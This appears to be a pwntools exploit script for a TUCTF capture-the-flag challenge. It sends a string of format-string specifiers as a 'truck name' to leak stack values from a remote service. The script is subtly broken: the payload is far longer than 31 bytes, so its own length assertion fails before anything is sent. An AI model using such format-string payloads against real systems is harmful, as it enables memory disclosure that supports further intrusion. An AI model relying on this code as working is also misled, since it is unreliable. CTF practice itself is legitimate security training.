from pwn import *

HOST = "chal.tuctf.com"
PORT = 30008

context.log_level = "error"

io = remote(HOST, PORT)

io.recvuntil(b"> ")
io.sendline(b"1")

io.recvuntil(b"Truck name: ")

payload = b"|".join(
    f"%{i}$016lx".encode()
    for i in range(1, 31)
)

assert len(payload) <= 31
io.sendline(payload)

io.recvuntil(b"> ")
io.sendline(b"2")

data = io.recvuntil(b"> ")
print(data.decode(errors="replace"))

io.close()
